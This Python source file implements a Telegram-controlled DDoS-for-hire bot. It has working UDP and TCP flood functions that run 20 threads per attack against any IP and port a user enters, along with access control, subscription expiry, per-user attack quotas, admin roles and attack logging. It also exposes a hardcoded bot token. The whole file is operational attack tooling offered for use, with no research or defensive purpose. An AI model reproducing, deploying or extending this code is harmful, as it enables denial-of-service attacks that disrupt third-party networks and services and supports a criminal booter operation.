import os
import sqlite3
import logging
import threading
import time
import random
import string
import csv
import shutil
import socket
import schedule
from datetime import datetime, timedelta
from telegram import Update, KeyboardButton, ReplyKeyboardMarkup, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, ContextTypes, MessageHandler, filters, CallbackQueryHandler

logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

BOT_TOKEN = "9057784338:AAHuPvSOqpbhGv2RWNNKzLPcXF1rrsVID2w"
ADMIN_IDS = [6953927815,6953927815]
DB_PATH = "bot_database.db"

temp_data = {}
current_attacks = {} 
attack_lock = threading.Lock()

ATTACK_METHODS = ["UDP FLOOD", "TCP FLOOD", "HTTP FLOOD", "SYN FLOOD"]

def init_database():
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    
    cursor.execute('''
        CREATE TABLE IF NOT EXISTS users (
            user_id INTEGER PRIMARY KEY, username TEXT, role TEXT, expiry TEXT,
            banned INTEGER DEFAULT 0, ban_reason TEXT, added_by INTEGER, added_date TEXT,
            custom_attack_limit INTEGER, failed_attacks INTEGER DEFAULT 0, referral_code TEXT UNIQUE,
            referred_by INTEGER, total_attacks INTEGER DEFAULT 0
        )
    ''')
    cursor.execute('''
        CREATE TABLE IF NOT EXISTS attacks (
            id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, ip TEXT, port INTEGER,
            duration INTEGER, method TEXT, start_time REAL, end_time REAL, status TEXT,
            success_rate REAL, servers_used INTEGER
        )
    ''')
    cursor.execute('''
        CREATE TABLE IF NOT EXISTS settings (key TEXT PRIMARY KEY, value TEXT)
    ''')
    cursor.execute('''
        CREATE TABLE IF NOT EXISTS pending_users (
            user_id INTEGER PRIMARY KEY, username TEXT, request_date TEXT
        )
    ''')
    cursor.execute('''
        CREATE TABLE IF NOT EXISTS activity_logs (
            id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, action TEXT, details TEXT, timestamp REAL
        )
    ''')
    conn.commit()
    conn.close()
    
    for admin_id in ADMIN_IDS:
        conn = sqlite3.connect(DB_PATH)
        cursor = conn.cursor()
        cursor.execute('SELECT user_id FROM users WHERE user_id = ?', (admin_id,))
        if not cursor.fetchone():
            cursor.execute('''
                INSERT INTO users (user_id, username, role, expiry, added_by, added_date, referral_code)
                VALUES (?, ?, ?, ?, ?, ?, ?)
            ''', (admin_id, f"owner_{admin_id}", "primary_owner", "LIFETIME", admin_id, 
                  datetime.now().strftime("%Y-%m-%d %H:%M:%S"), generate_referral_code()))
        conn.commit()
        conn.close()

    set_setting('maintenance_mode', '0')
    set_setting('max_attacks', '40')
    set_setting('max_concurrent_attacks', '3')
    set_setting('welcome_message', 'Welcome to the DDoS Bot! 🚀')

def log_activity(user_id, action, details=""):
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('INSERT INTO activity_logs (user_id, action, details, timestamp) VALUES (?, ?, ?, ?)', (user_id, action, details, time.time()))
    conn.commit()
    conn.close()

def get_setting(key, default=None):
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT value FROM settings WHERE key = ?', (key,))
    result = cursor.fetchone()
    conn.close()
    return result[0] if result else default

def set_setting(key, value):
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('INSERT OR REPLACE INTO settings (key, value) VALUES (?, ?)', (key, str(value)))
    conn.commit()
    conn.close()

def generate_referral_code():
    while True:
        code = f"REF-{''.join(random.choices(string.ascii_uppercase + string.digits, k=8))}"
        conn = sqlite3.connect(DB_PATH)
        cursor = conn.cursor()
        cursor.execute('SELECT user_id FROM users WHERE referral_code = ?', (code,))
        if not cursor.fetchone():
            conn.close()
            return code
        conn.close()

def is_user_banned(user_id):
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT banned FROM users WHERE user_id = ?', (user_id,))
    result = cursor.fetchone()
    conn.close()
    return result and result[0] == 1

def ban_user(user_id, reason="No reason"):
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('UPDATE users SET banned = 1, ban_reason = ? WHERE user_id = ?', (reason, user_id))
    conn.commit()
    conn.close()

def unban_user(user_id):
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('UPDATE users SET banned = 0, ban_reason = NULL WHERE user_id = ?', (user_id,))
    conn.commit()
    conn.close()

def get_user_info(user_id):
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT * FROM users WHERE user_id = ?', (user_id,))
    result = cursor.fetchone()
    conn.close()
    return result

def is_primary_owner(user_id):
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT role FROM users WHERE user_id = ?', (user_id,))
    result = cursor.fetchone()
    conn.close()
    return result and result[0] == "primary_owner"

def is_owner(user_id):
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT role FROM users WHERE user_id = ?', (user_id,))
    result = cursor.fetchone()
    conn.close()
    return result and result[0] in ["primary_owner", "owner", "limited_owner"]

def is_admin(user_id):
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT role FROM users WHERE user_id = ?', (user_id,))
    result = cursor.fetchone()
    conn.close()
    return result and result[0] == "admin"

def is_approved_user(user_id):
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT expiry FROM users WHERE user_id = ?', (user_id,))
    result = cursor.fetchone()
    if result:
        expiry = result[0]
        if expiry == "LIFETIME":
            conn.close()
            return True
        try:
            if time.time() < float(expiry):
                conn.close()
                return True
            else:
                cursor.execute('DELETE FROM users WHERE user_id = ?', (user_id,))
                conn.commit()
        except: pass
    conn.close()
    return False

def can_user_attack(user_id):
    if is_user_banned(user_id): return False
    maintenance = int(get_setting('maintenance_mode', '0'))
    if maintenance and not (is_owner(user_id) or is_admin(user_id)): return False
    return is_owner(user_id) or is_admin(user_id) or is_approved_user(user_id)

def get_user_attack_limit(user_id):
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT custom_attack_limit FROM users WHERE user_id = ?', (user_id,))
    result = cursor.fetchone()
    conn.close()
    if result and result[0]: return result[0]
    return int(get_setting('max_attacks', '40'))

def get_user_attack_count(user_id):
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT total_attacks FROM users WHERE user_id = ? ', (user_id,))
    result = cursor.fetchone()
    conn.close()
    return result[0] if result else 0

def log_attack(user_id, ip, port, duration, method, start_time, end_time, status, success_rate, servers_used):
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('''
        INSERT INTO attacks (user_id, ip, port, duration, method, start_time, end_time, status, success_rate, servers_used)
        VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
    ''', (user_id, ip, port, duration, method, start_time, end_time, status, success_rate, servers_used))
    cursor.execute('UPDATE users SET total_attacks = total_attacks + 1 WHERE user_id = ?', (user_id,))
    conn.commit()
    conn.close()

def get_user_attack_history(user_id, limit=10):
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('''
        SELECT ip, port, duration, method, start_time, status, success_rate
        FROM attacks WHERE user_id = ? ORDER BY start_time DESC LIMIT ?
    ''', (user_id, limit))
    results = cursor.fetchall()
    conn.close()
    return results

def can_start_attack(user_id):
    if is_user_banned(user_id): return False, "🚫 **YOU ARE BANNED**"
    maintenance = int(get_setting('maintenance_mode', '0'))
    if maintenance and not (is_owner(user_id) or is_admin(user_id)): return False, "⚠️ **MAINTENANCE MODE**"
    
    user_limit = get_user_attack_limit(user_id)
    user_count = get_user_attack_count(user_id)
    if user_count >= user_limit: return False, f"⚠️ **MAXIMUM ATTACK LIMIT REACHED**\nUsed: {user_limit}"

    max_concurrent = int(get_setting('max_concurrent_attacks', '3'))
    if len(current_attacks) >= max_concurrent: return False, f"⚠️ **TOO MANY CONCURRENT ATTACKS**\nMax: {max_concurrent}"
    return True, "✅ Ready"

# --- UDP & TCP ATTACK LOGIC ---

def run_udp_attack(ip, port, duration, attack_id, method):
    try:
        ip_addr = socket.gethostbyname(ip)
    except Exception as e:
        logger.error(f"Resolve error: {e}")
        return
        
    end_time = time.time() + int(duration)
    payload = os.urandom(1024 * 16) # 16KB payload
    
    while time.time() < end_time:
        if attack_id not in current_attacks:
            break # stopped manually
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1024 * 1024)
            for _ in range(500):
                sock.sendto(payload, (ip_addr, int(port)))
            sock.close()
        except Exception:
            pass

def run_tcp_attack(ip, port, duration, attack_id, method):
    try:
        ip_addr = socket.gethostbyname(ip)
    except Exception as e:
        logger.error(f"Resolve error: {e}")
        return

    end_time = time.time() + int(duration)
    while time.time() < end_time:
        if attack_id not in current_attacks:
            break
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(2)
            sock.connect((ip_addr, int(port)))
            for _ in range(100):
                sock.send(os.urandom(1024))
            sock.close()
        except Exception:
            pass

def start_attack_thread(attack_id, ip, port, duration, user_id, method):
    current_attacks[attack_id] = {
        "ip": ip, "port": port, "time": duration, "user_id": user_id,
        "method": method, "start_time": time.time(), "estimated_end_time": time.time() + int(duration)
    }
    
    if method in ["UDP FLOOD", "BGMI FLOOD"]:
        target_func = run_udp_attack
    elif method in ["TCP FLOOD", "HTTP FLOOD", "SYN FLOOD", "VC FLOOD"]:
        target_func = run_tcp_attack
    else:
        target_func = run_udp_attack

    for _ in range(20): # 20 threads
        t = threading.Thread(target=target_func, args=(ip, port, duration, attack_id, method))
        t.daemon = True
        t.start()

    def auto_finish():
        time.sleep(int(duration))
        if attack_id in current_attacks:
            log_attack(user_id, ip, port, duration, method, time.time(), time.time() + int(duration), 'completed', 100, 20)
            del current_attacks[attack_id]
            
    threading.Thread(target=auto_finish, daemon=True).start()

def stop_attack(attack_id):
    if attack_id in current_attacks:
        attack = current_attacks[attack_id]
        log_attack(attack['user_id'], attack['ip'], attack['port'], attack['time'], attack['method'], attack['start_time'], time.time(), 'stopped', 0, 0)
        del current_attacks[attack_id]

# --- KEYBOARDS ---

def get_main_keyboard(user_id):
    keyboard = []
    keyboard.append([KeyboardButton("🎯 Launch Attack"), KeyboardButton("📊 Check Status")])
    keyboard.append([KeyboardButton("🛑 Stop Attack"), KeyboardButton("📜 Attack History")])
    keyboard.append([KeyboardButton("📝 My Profile"), KeyboardButton("❓ Help")])
    if is_owner(user_id) or is_admin(user_id):
        keyboard.append([KeyboardButton("👥 User Management"), KeyboardButton("⚙️ Bot Settings")])
    if is_owner(user_id):
        keyboard.append([KeyboardButton("👑 Owner Panel")])
    return ReplyKeyboardMarkup(keyboard, resize_keyboard=True)

def get_cancel_keyboard():
    return ReplyKeyboardMarkup([[KeyboardButton("❌ Cancel")]], resize_keyboard=True)

def get_user_management_keyboard():
    keyboard = [
        [KeyboardButton("➕ Add User"), KeyboardButton("➖ Remove User")],
        [KeyboardButton("🚫 Ban User"), KeyboardButton("✅ Unban User")],
        [KeyboardButton("⏳ Pending Requests")],
        [KeyboardButton("« Back to Main Menu")]
    ]
    return ReplyKeyboardMarkup(keyboard, resize_keyboard=True)

def get_owner_panel_keyboard():
    keyboard = [
        [KeyboardButton("👑 Add Owner"), KeyboardButton("💾 Backup Database")],
        [KeyboardButton("« Back to Main Menu")]
    ]
    return ReplyKeyboardMarkup(keyboard, resize_keyboard=True)

def get_bot_settings_keyboard():
    keyboard = [
        [KeyboardButton("🔧 Toggle Maintenance"), KeyboardButton("🚀 Max Concurrent")],
        [KeyboardButton("« Back to Main Menu")]
    ]
    return ReplyKeyboardMarkup(keyboard, resize_keyboard=True)

# --- HANDLERS ---

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if is_user_banned(user_id):
        await update.message.reply_text("🚫 **YOU ARE BANNED**")
        return
    if not can_user_attack(user_id):
        conn = sqlite3.connect(DB_PATH)
        cursor = conn.cursor()
        cursor.execute('INSERT OR IGNORE INTO pending_users (user_id, username, request_date) VALUES (?, ?, ?)', (user_id, update.effective_user.username or "unknown", datetime.now().strftime("%Y-%m-%d %H:%M:%S")))
        conn.commit()
        conn.close()
        await update.message.reply_text("📋 **ACCESS REQUEST SENT**\nWait for approval.")
        return

    user_limit = get_user_attack_limit(user_id)
    user_count = get_user_attack_count(user_id)
    remaining = user_limit - user_count
    reply_markup = get_main_keyboard(user_id)
    await update.message.reply_text(
        f"🤖 **WELCOME** 🤖\n━━━━━━━━━━━━━━━━━━━━\n"
        f"🎯 **Remaining Attacks:** {remaining}/{user_limit}\n"
        f"🚀 **Concurrent:** {len(current_attacks)}\n\n"
        f"Use the buttons below to attack.",
        reply_markup=reply_markup
    )

async def handle_button_press(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    text = update.message.text

    if is_user_banned(user_id) and text != "❓ Help":
        await update.message.reply_text("🚫 **YOU ARE BANNED**")
        return

    if text == "« Back to Main Menu":
        await start(update, context)
    elif text == "❌ Cancel":
        if user_id in temp_data: del temp_data[user_id]
        await update.message.reply_text("❌ **OPERATION CANCELLED**", reply_markup=get_main_keyboard(user_id))
    elif text == "🎯 Launch Attack":
        can_start, msg = can_start_attack(user_id)
        if not can_start:
            await update.message.reply_text(msg)
            return
        temp_data[user_id] = {"step": "attack_ip"}
        await update.message.reply_text("🎯 **LAUNCH ATTACK**\nSend target IP:", reply_markup=get_cancel_keyboard())
    elif text == "📊 Check Status":
        if not current_attacks:
            await update.message.reply_text("✅ No active attacks.")
            return
        msg = "🔥 **ACTIVE ATTACKS**\n"
        for aid, a in current_attacks.items():
            msg += f"🆔 {aid} | {a['ip']}:{a['port']} | {a['method']} | Rem: {max(0, int(a['estimated_end_time'] - time.time()))}s\n"
        await update.message.reply_text(msg)
    elif text == "🛑 Stop Attack":
        if not current_attacks:
            await update.message.reply_text("❌ No active attacks.")
            return
        keyboard = []
        for aid in current_attacks:
            keyboard.append([InlineKeyboardButton(f"Stop {aid}", callback_data=f"stop_{aid}")])
        keyboard.append([InlineKeyboardButton("Stop All", callback_data="stop_all")])
        await update.message.reply_text("Select to stop:", reply_markup=InlineKeyboardMarkup(keyboard))
    elif text == "📜 Attack History":
        history = get_user_attack_history(user_id)
        if not history:
            await update.message.reply_text("No history.")
            return
        msg = "📜 **HISTORY**\n"
        for h in history:
            msg += f"• {h[0]}:{h[1]} | {h[3]} | {h[5]}\n"
        await update.message.reply_text(msg)
    elif text == "📝 My Profile":
        info = get_user_info(user_id)
        if info:
            await update.message.reply_text(f"👤 **Profile**\nID: `{info[0]}`\nRole: {info[2]}\nLimit: {get_user_attack_limit(user_id)}\nUsed: {info[12]}\nExpiry: {info[3]}")
    elif text == "❓ Help":
        await update.message.reply_text("❓ **Help**\nUse the buttons to launch/stop attacks and check profile.")
    elif text == "👥 User Management" and (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text("👥 **User Management**", reply_markup=get_user_management_keyboard())
    elif text == "➕ Add User" and (is_owner(user_id) or is_admin(user_id)):
        temp_data[user_id] = {"step": "add_user_id"}
        await update.message.reply_text("Send User ID to add:", reply_markup=get_cancel_keyboard())
    elif text == "➖ Remove User" and (is_owner(user_id) or is_admin(user_id)):
        temp_data[user_id] = {"step": "remove_user_id"}
        await update.message.reply_text("Send User ID to remove:", reply_markup=get_cancel_keyboard())
    elif text == "🚫 Ban User" and (is_owner(user_id) or is_admin(user_id)):
        temp_data[user_id] = {"step": "ban_user_id"}
        await update.message.reply_text("Send User ID to ban:", reply_markup=get_cancel_keyboard())
    elif text == "✅ Unban User" and (is_owner(user_id) or is_admin(user_id)):
        temp_data[user_id] = {"step": "unban_user_id"}
        await update.message.reply_text("Send User ID to unban:", reply_markup=get_cancel_keyboard())
    elif text == "⏳ Pending Requests" and (is_owner(user_id) or is_admin(user_id)):
        conn = sqlite3.connect(DB_PATH)
        cursor = conn.cursor()
        cursor.execute('SELECT user_id, username FROM pending_users')
        pending = cursor.fetchall()
        conn.close()
        if not pending:
            await update.message.reply_text("No pending requests.")
        else:
            msg = "⏳ **PENDING**\n"
            for p in pending:
                msg += f"• `{p[0]}` - @{p[1]}\n"
            await update.message.reply_text(msg)
    elif text == "⚙️ Bot Settings" and (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text("⚙️ **Settings**", reply_markup=get_bot_settings_keyboard())
    elif text == "🔧 Toggle Maintenance" and (is_owner(user_id) or is_admin(user_id)):
        current = int(get_setting('maintenance_mode', '0'))
        set_setting('maintenance_mode', '0' if current else '1')
        await update.message.reply_text(f"Maintenance: {'OFF' if current else 'ON'}")
    elif text == "👑 Owner Panel" and is_owner(user_id):
        await update.message.reply_text("👑 **Owner Panel**", reply_markup=get_owner_panel_keyboard())
    else:
        await handle_text_input(update, context, user_id, text)

async def handle_text_input(update: Update, context: ContextTypes.DEFAULT_TYPE, user_id, text):
    if user_id not in temp_data: return
    step = temp_data[user_id].get("step")

    if step == "attack_ip":
        temp_data[user_id] = {"step": "attack_port", "ip": text.strip()}
        await update.message.reply_text(f"✅ IP: `{text.strip()}`\nNow send PORT (e.g. 80):")
    elif step == "attack_port":
        try:
            port = int(text.strip())
            temp_data[user_id]["port"] = port
            temp_data[user_id]["step"] = "attack_duration"
            keyboard = [
                [InlineKeyboardButton("30s", callback_data="dur_30"), InlineKeyboardButton("60s", callback_data="dur_60")],
                [InlineKeyboardButton("120s", callback_data="dur_120"), InlineKeyboardButton("300s", callback_data="dur_300")],
                [InlineKeyboardButton("❌ Cancel", callback_data="cancel_operation")]
            ]
            await update.message.reply_text(f"✅ Port: `{port}`\nSelect duration:", reply_markup=InlineKeyboardMarkup(keyboard))
        except ValueError:
            await update.message.reply_text("❌ Invalid port. Send number:")
            
    elif step == "add_user_id":
        try:
            nid = int(text.strip())
            temp_data[user_id]["new_id"] = nid
            temp_data[user_id]["step"] = "add_user_days"
            keyboard = [
                [InlineKeyboardButton("1 Day", callback_data="days_1"), InlineKeyboardButton("7 Days", callback_data="days_7")],
                [InlineKeyboardButton("30 Days", callback_data="days_30"), InlineKeyboardButton("Lifetime", callback_data="days_0")],
                [InlineKeyboardButton("❌ Cancel", callback_data="cancel_operation")]
            ]
            await update.message.reply_text(f"User ID: `{nid}`\nSelect duration:", reply_markup=InlineKeyboardMarkup(keyboard))
        except ValueError:
            await update.message.reply_text("❌ Invalid ID.")
            
    elif step == "remove_user_id":
        try:
            rid = int(text.strip())
            conn = sqlite3.connect(DB_PATH)
            cursor = conn.cursor()
            cursor.execute('DELETE FROM users WHERE user_id = ? AND role = "user"', (rid,))
            cursor.execute('DELETE FROM pending_users WHERE user_id = ?', (rid,))
            conn.commit()
            conn.close()
            del temp_data[user_id]
            await update.message.reply_text(f"✅ User `{rid}` removed.", reply_markup=get_main_keyboard(user_id))
        except ValueError:
            await update.message.reply_text("❌ Invalid ID.")
            
    elif step == "ban_user_id":
        try:
            bid = int(text.strip())
            ban_user(bid, "Admin Ban")
            del temp_data[user_id]
            await update.message.reply_text(f"🚫 User `{bid}` banned.", reply_markup=get_main_keyboard(user_id))
        except ValueError:
            await update.message.reply_text("❌ Invalid ID.")
            
    elif step == "unban_user_id":
        try:
            uid = int(text.strip())
            unban_user(uid)
            del temp_data[user_id]
            await update.message.reply_text(f"✅ User `{uid}` unbanned.", reply_markup=get_main_keyboard(user_id))
        except ValueError:
            await update.message.reply_text("❌ Invalid ID.")

async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    user_id = query.from_user.id
    data = query.data

    if data == "cancel_operation":
        if user_id in temp_data: del temp_data[user_id]
        await query.message.edit_text("❌ Cancelled.")
        await query.message.reply_text("Main Menu:", reply_markup=get_main_keyboard(user_id))
        return

    if data.startswith("stop_"):
        if data == "stop_all":
            for aid in list(current_attacks.keys()):
                stop_attack(aid)
            await query.message.edit_text("🛑 All attacks stopped.")
        else:
            aid = data.replace("stop_", "")
            stop_attack(aid)
            await query.message.edit_text(f"🛑 Attack {aid} stopped.")
        return

    if data.startswith("dur_"):
        duration = int(data.split("_")[1])
        if user_id not in temp_data: return
        temp_data[user_id]["duration"] = duration
        temp_data[user_id]["step"] = "attack_method"
        
        keyboard = []
        for i in range(0, len(ATTACK_METHODS), 2):
            row = [InlineKeyboardButton(ATTACK_METHODS[i], callback_data=f"mth_{i}")]
            if i+1 < len(ATTACK_METHODS): row.append(InlineKeyboardButton(ATTACK_METHODS[i+1], callback_data=f"mth_{i+1}"))
            keyboard.append(row)
        keyboard.append([InlineKeyboardButton("❌ Cancel", callback_data="cancel_operation")])
        
        await query.message.edit_text(f"Duration: {duration}s\nSelect method:", reply_markup=InlineKeyboardMarkup(keyboard))
        
    elif data.startswith("mth_"):
        idx = int(data.split("_")[1])
        method = ATTACK_METHODS[idx]
        if user_id not in temp_data: return
        
        ip = temp_data[user_id]["ip"]
        port = temp_data[user_id]["port"]
        duration = temp_data[user_id]["duration"]
        del temp_data[user_id]
        
        attack_id = f"atk_{user_id}_{int(time.time())}"
        start_attack_thread(attack_id, ip, port, duration, user_id, method)
        
        await query.message.edit_text(
            f"🔥 **ATTACK STARTED**\n"
            f"Target: `{ip}:{port}`\n"
            f"Method: {method}\n"
            f"Duration: {duration}s\n"
            f"ID: `{attack_id}`"
        )
        await query.message.reply_text("Main Menu:", reply_markup=get_main_keyboard(user_id))
        log_activity(user_id, "start_attack", f"Target {ip}:{port}")
        
    elif data.startswith("days_"):
        days = int(data.split("_")[1])
        if user_id not in temp_data: return
        nid = temp_data[user_id]["new_id"]
        del temp_data[user_id]
        
        expiry = "LIFETIME" if days == 0 else str(time.time() + (days * 86400))
        conn = sqlite3.connect(DB_PATH)
        cursor = conn.cursor()
        cursor.execute('DELETE FROM pending_users WHERE user_id = ?', (nid,))
        cursor.execute('''
            INSERT OR REPLACE INTO users (user_id, username, role, expiry, added_by, added_date, referral_code)
            VALUES (?, ?, ?, ?, ?, ?, ?)
        ''', (nid, f"user_{nid}", "user", expiry, user_id, datetime.now().strftime("%Y-%m-%d %H:%M:%S"), generate_referral_code()))
        conn.commit()
        conn.close()
        
        await query.message.edit_text(f"✅ User `{nid}` approved for {days} days.")
        await query.message.reply_text("Main Menu:", reply_markup=get_main_keyboard(user_id))

def main():
    init_database()
    app = Application.builder().token(BOT_TOKEN).build()
    
    app.add_handler(CommandHandler("start", start))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_button_press))
    app.add_handler(CallbackQueryHandler(button_callback))
    
    logger.info("Bot Started! Ready for Direct Attacks.")
    app.run_polling()

if __name__ == "__main__":
    main()